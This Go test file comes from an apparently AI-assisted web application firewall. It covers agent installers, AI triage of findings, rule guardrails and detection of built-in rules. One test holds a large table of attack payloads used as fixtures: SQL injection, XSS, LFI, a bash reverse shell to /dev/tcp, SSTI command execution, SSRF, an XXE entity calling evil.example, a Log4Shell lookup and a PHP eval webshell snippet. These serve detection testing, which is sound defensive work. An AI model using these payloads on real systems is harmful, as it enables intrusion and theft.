package master

import (
	"bytes"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"regexp"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/waffer/waffer"
	"github.com/waffer/waffer/internal/agent"
	"github.com/waffer/waffer/internal/shared"
)

func TestMasterAgentLifecycleInstallersAndSelfHardening(t *testing.T) {
	tmp := t.TempDir()
	store, err := NewStore(filepath.Join(tmp, "test.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()

	_ = store.SetSetting("admin_pass_hash", HashString("secret123"))
	_ = store.SetSetting("public_url", "https://waf.example.com")

	srv, err := NewServer(store, NewAIEngine(), waffer.WebFS, tmp, "testsecret", "https://waf.example.com")
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv.Router())
	defer ts.Close()

	// 1. Login admin
	loginRes, err := http.Post(ts.URL+"/api/auth/login", "application/json", strings.NewReader(`{"password":"secret123"}`))
	if err != nil || loginRes.StatusCode != 200 {
		t.Fatalf("login failed: %v status=%v", err, loginRes)
	}
	cookies := loginRes.Cookies()
	_ = loginRes.Body.Close()

	// 2. Create unique Agent (verify legacy mode payload is normalized to trademark Zero-Config Auto)
	reqCreate, _ := http.NewRequest("POST", ts.URL+"/api/agents", strings.NewReader(`{"name":"web-prod","mode":"proxy","listen_addr":":8080","upstream_url":"http://127.0.0.1:80","watch_paths":["/var/www/html"]}`))
	reqCreate.Header.Set("Content-Type", "application/json")
	for _, c := range cookies {
		reqCreate.AddCookie(c)
	}
	resCreate, err := http.DefaultClient.Do(reqCreate)
	if err != nil || resCreate.StatusCode != 201 {
		t.Fatalf("create agent failed: %v", err)
	}
	var created struct {
		Agent      shared.AgentRecord `json:"agent"`
		Installers map[string]string  `json:"installers"`
	}
	_ = json.NewDecoder(resCreate.Body).Decode(&created)
	_ = resCreate.Body.Close()

	if created.Agent.Mode != "auto" || created.Agent.ListenAddr != "" || created.Agent.UpstreamURL != "" {
		t.Fatalf("expected unified auto mode with empty proxy fields, got mode=%q listen=%q upstream=%q", created.Agent.Mode, created.Agent.ListenAddr, created.Agent.UpstreamURL)
	}

	if !strings.Contains(created.Installers["linux_cmd"], "https://waf.example.com/install/") {
		t.Fatalf("unexpected linux installer cmd: %v", created.Installers["linux_cmd"])
	}
	if !strings.Contains(created.Installers["windows_cmd"], ".ps1") {
		t.Fatalf("unexpected windows installer cmd: %v", created.Installers["windows_cmd"])
	}

	// 3. Verify installer script downloads (Linux .sh, Windows .ps1, Windows .bat)
	tok := created.Installers["install_token"]
	for _, suffix := range []string{".sh", ".ps1", ".bat"} {
		r, err := http.Get(ts.URL + "/install/" + tok + suffix)
		if err != nil || r.StatusCode != 200 {
			t.Fatalf("installer %s failed: %v", suffix, err)
		}
		_ = r.Body.Close()
	}
	shBody := BuildLinuxInstaller("https://waf.example.com", &created.Agent, "tok_test")
	if !strings.Contains(shBody, "waffer-agent-darwin-arm64") || !strings.Contains(shBody, "com.waffer.agent") {
		t.Fatalf("expected macOS darwin-arm64 & launchd support in .sh installer")
	}

	// 4. Trigger Self-Hardening Incident from Agent -> verify rule created & analytics populated
	_, agentToken, err := store.GetAgentByInstallToken(tok)
	if err != nil {
		t.Fatal(err)
	}

	incBody, _ := json.Marshal(shared.BypassIncident{
		AgentID:        created.Agent.ID,
		TriggerType:    "response_leak",
		SourceIP:       "1.2.3.4",
		Method:         "POST",
		Path:           "/api/login",
		BodySample:     `{"user":"' OR 1=1 --"}`,
		ResponseStatus: 500,
		ResponseSample: "SQL syntax error",
	})
	reqInc, _ := http.NewRequest("POST", ts.URL+"/api/agent/incidents", bytes.NewReader(incBody))
	reqInc.Header.Set("Authorization", "Bearer "+agentToken)
	reqInc.Header.Set("Content-Type", "application/json")
	resInc, err := http.DefaultClient.Do(reqInc)
	if err != nil || resInc.StatusCode != 200 {
		t.Fatalf("incident post failed: %v", err)
	}
	_ = resInc.Body.Close()

	// Check analytics across granularities
	for _, gran := range []string{"hour", "day", "month", "year"} {
		reqA, _ := http.NewRequest("GET", ts.URL+"/api/analytics?granularity="+gran, nil)
		for _, c := range cookies {
			reqA.AddCookie(c)
		}
		resA, err := http.DefaultClient.Do(reqA)
		if err != nil || resA.StatusCode != 200 {
			t.Fatalf("analytics %s failed: %v", gran, err)
		}
		var ar AnalyticsResponse
		_ = json.NewDecoder(resA.Body).Decode(&ar)
		_ = resA.Body.Close()
		if ar.KPI.TotalAgents != 1 || ar.KPI.HardeningRules < 1 || len(ar.TimeSeries) == 0 {
			t.Fatalf("unexpected analytics for %s: %+v", gran, ar.KPI)
		}
	}
}

func TestMasterBulkFindingsAnalyzeAndStatus(t *testing.T) {
	tmp := t.TempDir()
	store, err := NewStore(filepath.Join(tmp, "bulk.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()

	_ = store.SetSetting("admin_pass_hash", HashString("secret123"))

	// Mock OpenAI-compatible AI endpoint
	aiCalls := 0
	mockAI := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		aiCalls++
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"choices":[{"message":{"content":"False positive: library JS minified standar."}}]}`))
	}))
	defer mockAI.Close()

	_ = store.SaveAISettings(shared.AISettings{
		Provider: "custom",
		APIKey:   "test-key",
		BaseURL:  mockAI.URL,
		Model:    "gpt-4o-mini",
	})

	ag, err := store.CreateAgent(CreateAgentParams{Name: "blog"})
	if err != nil {
		t.Fatal(err)
	}

	// Two findings with identical (rule + snippet) should deduplicate to 1 AI call
	_ = store.SaveFinding(shared.Finding{
		ID: "fnd_1", AgentID: ag.Agent.ID, Category: "obfuscation", Severity: "high",
		FilePath: "/var/www/a.min.js", RuleMatched: "Hex Blob", Snippet: "String.fromCharCode(1,2,3)", Status: "open",
	})
	_ = store.SaveFinding(shared.Finding{
		ID: "fnd_2", AgentID: ag.Agent.ID, Category: "obfuscation", Severity: "high",
		FilePath: "/var/www/b.min.js", RuleMatched: "Hex Blob", Snippet: "String.fromCharCode(1,2,3)", Status: "open",
	})

	srv, err := NewServer(store, NewAIEngine(), waffer.WebFS, tmp, "sec", "http://localhost:9090")
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv.Router())
	defer ts.Close()

	loginRes, err := http.Post(ts.URL+"/api/auth/login", "application/json", strings.NewReader(`{"password":"secret123"}`))
	if err != nil {
		t.Fatal(err)
	}
	cookies := loginRes.Cookies()
	_ = loginRes.Body.Close()

	// Bulk AI analyze
	reqAI, _ := http.NewRequest("POST", ts.URL+"/api/findings/bulk-analyze", strings.NewReader(`{"ids":["fnd_1","fnd_2"]}`))
	reqAI.Header.Set("Content-Type", "application/json")
	for _, c := range cookies {
		reqAI.AddCookie(c)
	}
	resAI, err := http.DefaultClient.Do(reqAI)
	if err != nil || resAI.StatusCode != 200 {
		t.Fatalf("bulk-analyze failed: %v %v", err, resAI)
	}
	var aiOut struct {
		OK       bool `json:"ok"`
		Analyzed int  `json:"analyzed"`
		Failed   int  `json:"failed"`
	}
	_ = json.NewDecoder(resAI.Body).Decode(&aiOut)
	_ = resAI.Body.Close()
	if !aiOut.OK || aiOut.Analyzed != 2 || aiOut.Failed != 0 || aiCalls != 1 {
		t.Fatalf("unexpected bulk-analyze result: %+v aiCalls=%d", aiOut, aiCalls)
	}

	// Bulk resolve
	reqSt, _ := http.NewRequest("POST", ts.URL+"/api/findings/bulk-status", strings.NewReader(`{"ids":["fnd_1","fnd_2"],"status":"false_positive"}`))
	reqSt.Header.Set("Content-Type", "application/json")
	for _, c := range cookies {
		reqSt.AddCookie(c)
	}
	resSt, err := http.DefaultClient.Do(reqSt)
	if err != nil || resSt.StatusCode != 200 {
		t.Fatalf("bulk-status failed: %v", err)
	}
	_ = resSt.Body.Close()

	items, _ := store.GetFindingsByIDs([]string{"fnd_1", "fnd_2"})
	for _, it := range items {
		if it.Status != "false_positive" || !strings.Contains(it.AIAnalysis, "False positive") {
			t.Fatalf("expected updated status and AI analysis, got: %+v", it)
		}
	}
}

func TestMasterAutoTriageCacheAndHashReAlert(t *testing.T) {
	tmp := t.TempDir()
	store, err := NewStore(filepath.Join(tmp, "triage.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()

	_ = store.SetSetting("admin_pass_hash", HashString("secret123"))

	var aiCalls int32
	var aiMode int32 // 0 = benign, 1 = malicious
	mockAI := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&aiCalls, 1)
		w.Header().Set("Content-Type", "application/json")
		if atomic.LoadInt32(&aiMode) == 1 {
			_, _ = w.Write([]byte(`{"choices":[{"message":{"content":"{\"verdict\":\"malicious\",\"confidence\":96,\"summary\":\"Skimmer eval disisipkan di file JS.\"}"}}]}`))
			return
		}
		_, _ = w.Write([]byte(`{"choices":[{"message":{"content":"{\"verdict\":\"benign\",\"confidence\":94,\"summary\":\"Library JS standar tanpa payload berbahaya.\"}"}}]}`))
	}))
	defer mockAI.Close()

	_ = store.SaveAISettings(shared.AISettings{
		Provider:    "custom",
		APIKey:      "test-key",
		BaseURL:     mockAI.URL,
		Model:       "gpt-4o-mini",
		AutoAnalyze: true,
	})

	bundle, err := store.CreateAgent(CreateAgentParams{Name: "blog-auto"})
	if err != nil {
		t.Fatal(err)
	}

	srv, err := NewServer(store, NewAIEngine(), waffer.WebFS, tmp, "sec", "http://localhost:9090")
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv.Router())
	defer ts.Close()

	postFindings := func(list []shared.Finding) {
		b, _ := json.Marshal(list)
		req, _ := http.NewRequest("POST", ts.URL+"/api/agent/findings", bytes.NewReader(b))
		req.Header.Set("Authorization", "Bearer "+bundle.AgentToken)
		req.Header.Set("Content-Type", "application/json")
		resp, err := http.DefaultClient.Do(req)
		if err != nil || resp.StatusCode != 200 {
			t.Fatalf("post findings failed: %v %v", err, resp)
		}
		_ = resp.Body.Close()
	}

	// 1. Ambiguous obfuscation finding with hash_v1 -> auto-triaged to ai_safe
	postFindings([]shared.Finding{
		{
			ID: "fnd_auto_1", AgentID: bundle.Agent.ID, Category: "obfuscation", Severity: "high",
			FilePath: "/var/www/app.min.js", FileHash: "hash_v1", LineNumber: 1,
			RuleMatched: "Hex / CharCode Obfuscated Blob", Snippet: "String.fromCharCode(1,2,3)",
		},
		// Explicit webshell -> must NEVER auto-hide, always stay open!
		{
			ID: "fnd_shell_1", AgentID: bundle.Agent.ID, Category: "webshell", Severity: "critical",
			FilePath: "/var/www/shell.php", FileHash: "shell_h1", LineNumber: 1,
			RuleMatched: "PHP Eval Base64/Inflate Webshell", Snippet: "eval(base64_decode($_POST['x']))",
		},
	})

	// Wait for async autoTriageFinding
	var items []shared.Finding
	for i := 0; i < 60; i++ {
		items, _ = store.GetFindingsByIDs([]string{"fnd_auto_1", "fnd_shell_1"})
		if len(items) == 2 && items[0].Status == "ai_safe" {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}
	if len(items) != 2 || items[0].Status != "ai_safe" || !strings.Contains(items[0].AIAnalysis, "[BENIGN 94%]") {
		t.Fatalf("expected fnd_auto_1 to be ai_safe with BENIGN verdict, got: %+v", items)
	}
	if items[1].Status != "open" {
		t.Fatalf("expected explicit webshell fnd_shell_1 to stay open, got: %s", items[1].Status)
	}

	// 2. Re-scan same file with SAME hash -> must stay ai_safe and NOT trigger extra AI call
	postFindings([]shared.Finding{
		{
			AgentID: bundle.Agent.ID, Category: "obfuscation", Severity: "high",
			FilePath: "/var/www/app.min.js", FileHash: "hash_v1", LineNumber: 1,
			RuleMatched: "Hex / CharCode Obfuscated Blob", Snippet: "String.fromCharCode(1,2,3)",
		},
	})
	time.Sleep(30 * time.Millisecond)
	if atomic.LoadInt32(&aiCalls) != 1 {
		t.Fatalf("expected 1 total AI call after unchanged re-scan, got %d", aiCalls)
	}

	// 3. File tampered (hash_v2) -> must re-open and re-verify via AI!
	atomic.StoreInt32(&aiMode, 1)
	postFindings([]shared.Finding{
		{
			AgentID: bundle.Agent.ID, Category: "obfuscation", Severity: "high",
			FilePath: "/var/www/app.min.js", FileHash: "hash_v2", LineNumber: 1,
			RuleMatched: "Hex / CharCode Obfuscated Blob", Snippet: "eval(String.fromCharCode(1,2,3))",
		},
	})
	for i := 0; i < 60; i++ {
		items, _ = store.GetFindingsByIDs([]string{"fnd_auto_1"})
		if len(items) == 1 && strings.Contains(items[0].AIAnalysis, "[MALICIOUS 96%]") {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}
	if len(items) != 1 || items[0].Status != "open" || !strings.Contains(items[0].AIAnalysis, "[MALICIOUS 96%]") {
		t.Fatalf("expected tampered hash_v2 to re-open with MALICIOUS verdict, got: %+v", items)
	}
}

func TestProductionGuardrailsBudgetKillSwitchAndAuditChain(t *testing.T) {
	// 1. ValidateGeneratedRule rejects overbroad or clean-corpus-matching rules
	inc := shared.BypassIncident{
		AgentID: "agt_1", TriggerType: "response_leak", Method: "POST",
		Path: "/api/comment", Query: "", BodySample: "msg=EXPLOIT_PAYLOAD_99",
	}
	badOverbroad := shared.WAFRule{Pattern: "heartbeat", TargetField: "any", IsRegex: false}
	if ok, _ := ValidateGeneratedRule(badOverbroad, inc); ok {
		t.Fatal("expected rule matching clean corpus 'heartbeat' to be rejected")
	}
	goodRule := shared.WAFRule{Pattern: "EXPLOIT_PAYLOAD_99", TargetField: "body", PathPrefix: "/api/comment", IsRegex: false}
	if ok, reason := ValidateGeneratedRule(goodRule, inc); !ok {
		t.Fatalf("expected valid scoped rule to pass guardrail, got rejection: %s", reason)
	}

	// 2. Budget + Semantic Cache + Shadow Default + Kill Switch + Audit Log Chain
	tmp := t.TempDir()
	store, err := NewStore(filepath.Join(tmp, "prod.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()

	_ = store.SetSetting("admin_pass_hash", HashString("secret123"))

	var aiCalls int32
	mockAI := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&aiCalls, 1)
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"choices":[{"message":{"content":"{\"summary\":\"Patch bypass\",\"rule_name\":\"Block Bypass\",\"category\":\"xss\",\"severity\":\"high\",\"target_field\":\"query\",\"path_prefix\":\"/search\",\"pattern\":\"BYPASS_TOK_1\",\"is_regex\":false,\"reason\":\"blocks payload\"}"}}]}`))
	}))
	defer mockAI.Close()

	_ = store.SaveAISettings(shared.AISettings{
		Provider:       "custom",
		APIKey:         "test-key",
		BaseURL:        mockAI.URL,
		Model:          "gpt-4o-mini",
		AutoHarden:     true,
		AutoEnforceAI:  false, // Shadow mode by default!
		DailyCallLimit: 1,
	})

	bundle, _ := store.CreateAgent(CreateAgentParams{Name: "prod-web", Mode: "auto"})
	srv, err := NewServer(store, NewAIEngine(), waffer.WebFS, tmp, "sec", "http://localhost:9090")
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv.Router())
	defer ts.Close()

	postInc := func(path, query string) map[string]any {
		b, _ := json.Marshal(shared.BypassIncident{
			AgentID: bundle.Agent.ID, TriggerType: "reflected_payload",
			SourceIP: "203.0.113.10", Method: "GET", Path: path, Query: query, ResponseStatus: 200,
		})
		req, _ := http.NewRequest("POST", ts.URL+"/api/agent/incidents", bytes.NewReader(b))
		req.Header.Set("Authorization", "Bearer "+bundle.AgentToken)
		req.Header.Set("Content-Type", "application/json")
		resp, err := http.DefaultClient.Do(req)
		if err != nil || resp.StatusCode != 200 {
			t.Fatalf("post incident failed: %v %v", err, resp)
		}
		var out map[string]any
		_ = json.NewDecoder(resp.Body).Decode(&out)
		_ = resp.Body.Close()
		return out
	}

	// Incident 1 consumes the 1/1 daily budget and produces a SHADOW rule
	r1 := postInc("/search", "q=BYPASS_TOK_1")
	ruleObj := r1["rule"].(map[string]any)
	if ruleObj["action"] != "shadow" {
		t.Fatalf("expected AI rule to start in shadow mode, got %v", ruleObj["action"])
	}

	// Incident 2 (same signature) hits semantic_cache -> 0 extra LLM calls
	r2 := postInc("/search", "q=BYPASS_TOK_1")
	if r2["engine_used"] != "semantic_cache" {
		t.Fatalf("expected semantic_cache, got %v", r2["engine_used"])
	}

	// Incident 3 (new path) hits daily budget limit -> deterministic fallback
	r3 := postInc("/other", "q=BYPASS_TOK_2")
	if r3["engine_used"] != "fallback:daily_budget_exhausted" || atomic.LoadInt32(&aiCalls) != 1 {
		t.Fatalf("expected fallback:daily_budget_exhausted with 1 total AI call, got engine=%v calls=%d", r3["engine_used"], aiCalls)
	}

	// Promote rule -> verify Kill Switch forces it back to shadow in RulesHashForAgent
	ruleID := ruleObj["id"].(string)
	_ = store.PromoteRule(ruleID)
	store.RecordAudit("admin", "PROMOTE_RULE", ruleID, "test")

	loginRes, _ := http.Post(ts.URL+"/api/auth/login", "application/json", strings.NewReader(`{"password":"secret123"}`))
	cookies := loginRes.Cookies()
	_ = loginRes.Body.Close()

	reqKS, _ := http.NewRequest("POST", ts.URL+"/api/hardening/kill-switch", strings.NewReader(`{"paused":true}`))
	reqKS.Header.Set("Content-Type", "application/json")
	for _, c := range cookies {
		reqKS.AddCookie(c)
	}
	resKS, err := http.DefaultClient.Do(reqKS)
	if err != nil || resKS.StatusCode != 200 {
		t.Fatalf("kill-switch failed: %v %v", err, resKS)
	}
	_ = resKS.Body.Close()

	_, syncedRules, _, _ := store.RulesHashForAgent(bundle.Agent.ID)
	for _, sr := range syncedRules {
		if sr.ID == ruleID && sr.Action != "shadow" {
			t.Fatalf("expected kill-switch to downgrade %s to shadow, got %s", ruleID, sr.Action)
		}
	}

	// Verify append-only hash-chained audit log integrity
	logs, valid, err := store.ListAuditLogs(50)
	if err != nil || !valid || len(logs) < 2 {
		t.Fatalf("expected valid audit chain with >=2 entries, got valid=%v len=%d err=%v", valid, len(logs), err)
	}
}

func TestBuiltinPayloadsAllTheThingsRules(t *testing.T) {
	tmp := t.TempDir()
	store, err := NewStore(filepath.Join(tmp, "patt.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()

	rules, err := store.ListRules("*", false)
	if err != nil {
		t.Fatal(err)
	}
	if len(rules) < 13 {
		t.Fatalf("expected >=13 generalized builtin rules, got %d", len(rules))
	}
	for _, r := range rules {
		if r.IsRegex {
			if _, err := regexp.Compile(r.Pattern); err != nil {
				t.Fatalf("invalid RE2 regex for rule %s: %v", r.ID, err)
			}
		}
	}

	eng := agent.NewRuleEngine()
	eng.UpdateRules("h_patt", rules)

	attacks := []struct {
		name   string
		path   string
		query  string
		body   string
		header string
		ua     string
		want   string
	}{
		{"SQLi union comment", "/items", "id=1 UNION/**/ALL SELECT 1,2", "", "", "Mozilla/5.0", "sqli"},
		{"SQLi pg_sleep", "/items", "id=1;SELECT pg_sleep(5)--", "", "", "Mozilla/5.0", "sqli"},
		{"SQLi auth bypass", "/login", "", "user=' OR '1'='1' --&pass=x", "", "Mozilla/5.0", "sqli"},
		{"SQLi inline comment bypass", "/search", "s=1'/**/OR/**/'1'='1", "", "", "Mozilla/5.0", "sqli"},
		{"SQLi versioned comment bypass", "/search", "s=1'/*!50000OR*/'1'='1", "", "", "Mozilla/5.0", "sqli"},
		{"SQLi pipe OR bypass", "/search", "s=1'||'1'='1", "", "", "Mozilla/5.0", "sqli"},
		{"SQLi nested paren bypass", "/search", "s=1' OR((1=1))-- -", "", "", "Mozilla/5.0", "sqli"},
		{"SQLi hex bypass", "/search", "s=1' OR 0x313d31-- -", "", "", "Mozilla/5.0", "sqli"},
		{"SQLi paren bypass", "/search", "s=1' OR ('1'='1", "", "", "Mozilla/5.0", "sqli"},
		{"SQLi no-space OR R-03", "/", "s=1'OR'1'='1", "", "", "Mozilla/5.0", "sqli"},
		{"SQLi split-keyword comment R-04", "/", "s=1' O/**/R '1'='1", "", "", "Mozilla/5.0", "sqli"},
		{"XSS svg slash", "/search", "q=<sVg/oNloAd=alert(1)//>", "", "", "Mozilla/5.0", "xss"},
		{"XSS fullwidth bypass", "/search", "s=＜script＞alert(1)＜/script＞", "", "", "Mozilla/5.0", "xss"},
		{"XSS fullwidth img", "/search", "s=＜img src=x onerror=alert(1)＞", "", "", "Mozilla/5.0", "xss"},
		{"XSS HTML entity", "/search", "s=&#60;script&#62;alert(1)", "", "", "Mozilla/5.0", "xss"},
		{"XSS UTF-7", "/search", "s=+ADw-script+AD4-alert(1)", "", "", "Mozilla/5.0", "xss"},
		{"XSS tag dot obfuscation R-05", "/", "s=<scr.ipt>alert(1)</scr.ipt>", "", "", "Mozilla/5.0", "xss"},
		{"XSS marquee", "/search", "q=<marquee onstart=confirm(1)>", "", "", "Mozilla/5.0", "xss"},
		{"XSS data uri", "/go", "next=data:text/html,<script>alert(1)</script>", "", "", "Mozilla/5.0", "xss"},
		{"LFI encoded", "/dl", "file=/%2e%2e/%2e%2e/etc/passwd", "", "", "Mozilla/5.0", "lfi"},
		{"LFI php filter", "/view", "page=php://filter/convert.base64-encode/resource=config", "", "", "Mozilla/5.0", "lfi"},
		{"RCE IFS", "/ping", "host=127.0.0.1;cat${IFS}/var/log/syslog", "", "", "Mozilla/5.0", "rce"},
		{"RCE revshell", "/run", "", "cmd=bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "", "Mozilla/5.0", "rce"},
		{"SSTI Jinja2", "/greet", "name={{''.__class__.__mro__[1].__subclasses__()}}", "", "", "Mozilla/5.0", "ssti"},
		{"SSTI SpEL", "/calc", "q=${T(java.lang.Runtime).getRuntime().exec('id')}", "", "", "Mozilla/5.0", "ssti"},
		{"SSTI Polyglot", "/q", "name=${{<%[%'\"]}}\\", "", "", "Mozilla/5.0", "ssti"},
		{"SSRF Metadata", "/fetch", "url=http://169.254.169.254/latest/meta-data/", "", "", "Mozilla/5.0", "ssrf"},
		{"SSRF Gopher", "/fetch", "url=gopher://127.0.0.1:6379/_INFO", "", "", "Mozilla/5.0", "ssrf"},
		{"SSRF Loopback", "/webhook", "", `{"callback":"http://127.0.0.1:22/"}`, "", "Mozilla/5.0", "ssrf"},
		{"XXE ENTITY", "/xml", "", `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.example/xxe.dtd">]>`, "", "Mozilla/5.0", "xxe"},
		{"XSLT PHP", "/xsl", "", `<xsl:value-of select="system-property('xsl:vendor')"/>`, "", "Mozilla/5.0", "xxe"},
		{"NoSQL Mongo", "/api/login", "", `{"username":{"$ne":""},"password":{"$gt":""}}`, "", "Mozilla/5.0", "nosql"},
		{"Prototype Pollution", "/api/prefs", "", `{"__proto__":{"isAdmin":true}}`, "", "Mozilla/5.0", "prototype_pollution"},
		{"Java Deser", "/rpc", "", `payload=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==`, "", "Mozilla/5.0", "prototype_pollution"},
		{"PHP Object Inj", "/session", "data=O:4:\"User\":1:{s:4:\"role\";s:5:\"admin\";}", "", "", "Mozilla/5.0", "prototype_pollution"},
		{"CRLF Split", "/r", "next=/ok%0d%0aSet-Cookie:admin=1", "", "", "Mozilla/5.0", "crlf_ldap"},
		{"Log4Shell", "/", "", "", "X-Api-Version: ${jndi:ldap://evil.tld/a}", "Mozilla/5.0", "crlf_ldap"},
		{"LDAP Inj", "/users", "uid=*)(|(uid=*", "", "", "Mozilla/5.0", "crlf_ldap"},
		{"Sensitive Env", "/.env.production", "", "", "", "Mozilla/5.0", "scanner"},
		{"Source Map Probe", "/packs/js/main-abc.js.map", "", "", "", "Mozilla/5.0", "scanner"},
		{"Actuator Heapdump", "/actuator/heapdump", "", "", "", "Mozilla/5.0", "scanner"},
		{"Upload Double Ext", "/wp-content/uploads/2026/evil.php.jpg", "", "", "", "Mozilla/5.0", "webshell_probe"},
		{"ARTEX Dropped Webshell", "/z1219.jsp", "", "", "", "Mozilla/5.0", "webshell_probe"},
		{"Scanner UA", "/", "s=hello", "", "", "sqlmap/1.8.2", "scanner"},
		{"ARTEX UA", "/", "", "", "", "artex-enrich/1.0", "scanner"},
		{"Norma UA", "/", "", "", "", "norma/0.4", "scanner"},
		{"ScopeWeaver UA", "/", "", "", "", "ScopeWeaver/2.1", "scanner"},
		{"ARTEX Header Probe", "/", "", "", "X-ARTX-KEY: test", "Mozilla/5.0", "agentic_attack"},
		{"ARTEX Decoy Path", "/zzz-nonexistent-xyz123", "", "", "", "Mozilla/5.0", "agentic_attack"},
		{"ARTEX OAuth Probe", "/oauth/callback", "code=AAAA&state=notvalidb64!!", "", "", "Mozilla/5.0", "agentic_attack"},
		{"Unsigned JWT Probe", "/api/me", "token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.e30.", "", "", "Mozilla/5.0", "agentic_attack"},
		{"ARTEX LLM Output Probe", "/run", "", "cmd=Write-Output BB AAAA OKQUOTED", "", "Mozilla/5.0", "agentic_attack"},
		{"Judol Judi Bola Comment", "/wp-comments-post.php", "", "author=spammer&comment=Daftar agen judi bola sbobet mix parlay resmi", "", "Mozilla/5.0", "judol"},
		{"Judol Slot Gacor Comment", "/wp-comments-post.php", "", "author=spammer&comment=Main slot gacor hari ini maxwin slot link alternatif sbobet", "", "Mozilla/5.0", "judol"},
		{"Judol Anti Rungkad CTA", "/wp-comments-post.php", "", "comment=Bonus rollingan anti rungkad auto jp di server thailand", "", "Mozilla/5.0", "judol"},
		{"Judol G-01 Dataset Label 1", "/", "s=GACOR77 bonus new member 150% klik link di bio", "", "", "Mozilla/5.0", "judol"},
		{"Judol G-02 SLOT88 Standalone", "/", "s=SLOT88", "", "", "Mozilla/5.0", "judol"},
		{"Judol G-02 Maxwin Standalone", "/", "s=maxwin", "", "", "Mozilla/5.0", "judol"},
		{"Judol R-01 Spaced SLOT 88", "/", "s=S L O T 8 8", "", "", "Mozilla/5.0", "judol"},
		{"Judol R-01 SLOT 88", "/", "s=SLOT 88", "", "", "Mozilla/5.0", "judol"},
		{"Judol R-01 SL0T 88", "/", "s=SL0T 88", "", "", "Mozilla/5.0", "judol"},
		{"Judol R-01 Cyrillic Dze SLOT88", "/", "s=ЅLOT88", "", "", "Mozilla/5.0", "judol"},
		{"Judol R-02 Spaced judi", "/", "s=j u d i", "", "", "Mozilla/5.0", "judol"},
	}
	wantSeverity := map[string]string{
		"rule_builtin_sqli":           "critical",
		"rule_builtin_lfi":            "critical",
		"rule_builtin_rce":            "critical",
		"rule_builtin_ssti":           "critical",
		"rule_builtin_xxe":            "critical",
		"rule_builtin_webshell_probe": "critical",
		"rule_builtin_xss":            "high",
		"rule_builtin_ssrf":           "high",
		"rule_builtin_nosql":          "high",
		"rule_builtin_scanner_ua":     "medium",
	}
	for _, a := range attacks {
		matched, ok := eng.Match(a.path, a.query, a.body, a.header, a.ua, "203.0.113.50")
		if !ok || matched.Category != a.want {
			t.Fatalf("attack %q (%s): expected match category %s, got ok=%v matched=%+v", a.name, a.query+a.path+a.body, a.want, ok, matched)
		}
		if expSev, has := wantSeverity[matched.ID]; has && matched.Severity != expSev {
			t.Fatalf("expected %s severity to be %q per Bugcrowd VRT, got %q", matched.ID, expSev, matched.Severity)
		}
	}

	// Clean traffic corpus including a tech/security blog (must produce ZERO false positives!)
	clean := []struct {
		name   string
		path   string
		query  string
		body   string
		header string
		ua     string
	}{
		{"WP search Indo", "/", "s=cara mengamankan server linux dengan nginx", "", "Host: blog.cawantua.id", "Mozilla/5.0"},
		{"WP blog topic mentions sqlmap", "/", "s=tutorial sqlmap dan xss untuk pemula", "", "Host: blog.cawantua.id", "Mozilla/5.0"},
		{"WP comment prose", "/wp-comments-post.php", "", "comment=Artikelnya mantap, it's #1! Saya pakai `docker compose up` di localhost.", "Host: 127.0.0.1:8080", "Mozilla/5.0"},
		{"WP login", "/wp-login.php", "", "log=admin&pwd=Strong!Password#2026&wp-submit=Log+In", "Content-Type: application/x-www-form-urlencoded", "Mozilla/5.0"},
		{"WP ajax", "/wp-admin/admin-ajax.php", "action=heartbeat", "action=heartbeat&_nonce=a1b2c3d4", "", "Mozilla/5.0"},
		{"Rich HTML safe", "/wp-json/wp/v2/posts", "", `{"title":"Hello","content":"<p>Selamat datang! <a href=\"https://example.com\">Link</a></p>"}`, "", "Mozilla/5.0"},
		{"Healthcheck", "/api/health", "", `{"status":"ok","redirect_uri":"https://example.com/callback"}`, "Referer: http://127.0.0.1:9090/", "HealthChecker/1.0"},
		{"ACME challenge", "/.well-known/acme-challenge/token123", "", "", "", "Certbot/2.0"},
		{"Benign gaming review comment", "/wp-comments-post.php", "", "author=player&comment=Review Protocol Zero bagus, mekanik bola dan slot inventori rapi!", "", "Mozilla/5.0"},
		{"Benign e-commerce deposit note", "/wp-comments-post.php", "", "comment=deposit minimal 50rb untuk member baru toko online kami", "", "Mozilla/5.0"},
	}
	for _, c := range clean {
		if matched, ok := eng.Match(c.path, c.query, c.body, c.header, c.ua, "198.51.100.10"); ok {
			t.Fatalf("clean sample %q triggered false positive rule %s (%s): %q", c.name, matched.ID, matched.Category, matched.Pattern)
		}
	}
}

func TestDefaultAllowlistDoesNotBypassLocalhost(t *testing.T) {
	store, err := NewStore(filepath.Join(t.TempDir(), "test.db"))
	if err != nil {
		t.Fatal(err)
	}
	allow := store.GetAllowlist()
	for _, cidr := range allow.CIDRs {
		if strings.Contains(cidr, "127.0.0.1") || strings.Contains(cidr, "::1") {
			t.Fatalf("default allowlist must not bypass localhost (%q)", cidr)
		}
	}
}

func TestMediumSeverityBlockedTrafficEmitsNotification(t *testing.T) {
	tmp := t.TempDir()
	store, err := NewStore(filepath.Join(tmp, "test.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()

	srv, err := NewServer(store, NewAIEngine(), waffer.WebFS, tmp, "testsecret", "https://waf.example.com")
	if err != nil {
		t.Fatal(err)
	}
